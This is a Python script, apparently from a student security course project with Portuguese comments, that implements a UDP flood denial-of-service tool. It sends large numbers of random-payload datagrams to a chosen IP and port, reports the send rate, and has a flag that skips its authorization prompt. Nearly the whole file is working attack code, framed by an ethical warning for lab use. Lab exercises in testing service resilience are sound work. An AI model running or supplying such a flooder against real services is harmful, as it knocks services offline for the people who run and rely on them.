#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""UDP Flood (DoS) - Projeto LPD
------------------------------
Envia um grande número de pacotes UDP para um IP/porta remota, de forma a
testar a resistência de um serviço (ataque de negação de serviço - DoS).

AVISO ÉTICO/LEGAL:
  Esta ferramenta só deve ser usada contra máquinas próprias ou com
  autorização explícita, em ambiente de laboratório controlado.
  Usar contra terceiros sem autorização é ilegal.

Técnica:
  Abrimos um socket UDP e enviamos repetidamente um datagrama com dados
  aleatórios para o alvo. O UDP não tem ligação (não há handshake), por isso
  cada envio é imediato. Um volume elevado pode saturar o alvo.

Uso:
  python3 udpflood.py <ip> <porta> [-n 1000] [-s 1024]
  python3 udpflood.py 127.0.0.1 9999 -n 500"""

import socket     # envio dos datagramas UDP
import argparse   # argumentos de linha de comando
import os         # geracao de dados aleatorios (os.urandom)
import sys
import time


def udp_flood(ip, porta, n_pacotes, tamanho):
    """Envia n_pacotes datagramas UDP de 'tamanho' bytes para ip:porta.
Devolve quantos pacotes foram enviados com sucesso."""
    # SOCK_DGRAM = UDP. Nao ha ligacao, logo nao e preciso connect().
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    dados = os.urandom(tamanho)          # carga util aleatoria
    enviados = 0
    inicio = time.time()
    try:
        for i in range(n_pacotes):
            s.sendto(dados, (ip, porta))  # envia um datagrama para o alvo
            enviados += 1
            # feedback a cada 100 pacotes para nao poluir o ecra
            if enviados % 100 == 0:
                print(f"    ... {enviados} pacotes enviados", end="\r")
    except KeyboardInterrupt:
        print("\n[!] Interrompido pelo utilizador.")
    except socket.error as e:
        print(f"\n[!] Erro de socket: {e}")
    finally:
        s.close()
    duracao = time.time() - inicio
    taxa = enviados / duracao if duracao > 0 else 0
    print(f"\n[*] {enviados} pacotes UDP enviados em {duracao:.2f}s ({taxa:.0f} pps)")
    return enviados


def main():
    parser = argparse.ArgumentParser(description="UDP Flood para testes DoS controlados (Projeto LPD).")
    parser.add_argument("ip", help="IP alvo (deve ser proprio ou autorizado)")
    parser.add_argument("porta", type=int, help="porta UDP alvo")
    parser.add_argument("-n", "--numero", type=int, default=1000,
                        help="numero de pacotes a enviar (default: 1000)")
    parser.add_argument("-s", "--tamanho", type=int, default=1024,
                        help="tamanho de cada pacote em bytes (default: 1024)")
    parser.add_argument("--forcar", action="store_true",
                        help="nao pedir confirmacao (uso em scripts)")
    args = parser.parse_args()

    # Salvaguarda: confirmar antes de disparar, a menos que --forcar
    print(f"[!] Vai enviar {args.numero} pacotes UDP de {args.tamanho} bytes para {args.ip}:{args.porta}")
    if not args.forcar:
        resposta = input("    Confirma que tem autorizacao para este alvo? (s/N) ")
        if resposta.strip().lower() != "s":
            print("[-] Cancelado.")
            sys.exit(0)

    udp_flood(args.ip, args.porta, args.numero, args.tamanho)


if __name__ == "__main__":
    main()
